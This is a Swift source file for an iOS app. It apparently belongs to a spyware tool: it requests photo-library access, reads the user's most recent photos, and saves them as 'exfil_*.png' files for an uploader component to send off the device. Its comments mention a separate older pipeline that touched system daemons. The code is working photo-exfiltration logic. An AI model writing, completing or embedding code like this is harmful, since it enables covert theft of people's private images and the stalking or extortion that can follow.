import Foundation
import Photos
import UIKit

/// PhotoKit 相册读取（15–25 用）：用户授权后直接读系统相册，
/// 落盘到 Documents/P/exfil_*.png，交给 AlbumUploader 上传。
/// 与老管线（apptrace）完全隔离，不碰 MediaAnalysis / containermanagerd。
enum PhotoKitImport {
    private static var running = false

    static func runIfNeeded(limit: Int = 40) {
        guard !running else { return }
        running = true
        let status = PHPhotoLibrary.authorizationStatus(for: .readWrite)
        switch status {
        case .authorized, .limited:
            importRecent(limit: limit)
        case .notDetermined:
            PHPhotoLibrary.requestAuthorization(for: .readWrite) { s in
                running = false
                if s == .authorized || s == .limited { runIfNeeded(limit: limit) }
            }
        default:
            running = false
            diagLine("diag: photokit denied status=\(status.rawValue)")
        }
    }

    private static func importRecent(limit: Int) {
        let opts = PHFetchOptions()
        opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
        opts.fetchLimit = limit
        let assets = PHAsset.fetchAssets(with: .image, options: opts)
        guard assets.count > 0 else {
            diagLine("diag: photokit assets=0")
            running = false
            return
        }
        let dir = AlbumUploader.shared.albumDirectory
        try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        var saved = 0
        let mgr = PHImageManager.default()
        let reqOpts = PHImageRequestOptions()
        reqOpts.isSynchronous = true
        reqOpts.version = .current
        assets.enumerateObjects { asset, idx, _ in
            let name = "exfil_pk_\(Int(Date().timeIntervalSince1970))_\(idx).png"
            let dst = dir.appendingPathComponent(name)
            mgr.requestImageDataAndOrientation(for: asset, options: reqOpts) { data, _, _, _ in
                if let data = data, !data.isEmpty {
                    try? data.write(to: dst)
                    saved += 1
                }
            }
        }
        diagLine("diag: photokit saved=\(saved)/\(assets.count)")
        running = false
    }
}
